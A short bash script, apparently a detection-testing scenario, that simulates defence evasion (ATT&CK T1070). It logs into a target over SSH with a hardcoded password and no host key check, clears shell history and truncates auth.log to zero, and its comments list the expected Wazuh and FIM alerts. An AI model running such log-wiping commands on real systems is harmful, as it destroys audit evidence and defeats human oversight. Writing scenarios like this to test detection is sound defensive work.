#!/usr/bin/env bash
# Scenario 6 - Defence evasion: attacker tries to remove evidence. ATT&CK T1070.002, T1070.003
# Expected: FIM alerts on log truncation, Wazuh 591 (log file size reduced)
. /attacks/lib.sh
PASS=${PASS:-summer2024}
banner "Clearing bash history and truncating auth.log"
sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no deploy@"$TARGET" "
  history -c; rm -f ~/.bash_history
  echo '$PASS' | sudo -S truncate -s 0 /var/log/auth.log"
echo "Logs were already shipped to the SIEM, so the evidence survives."
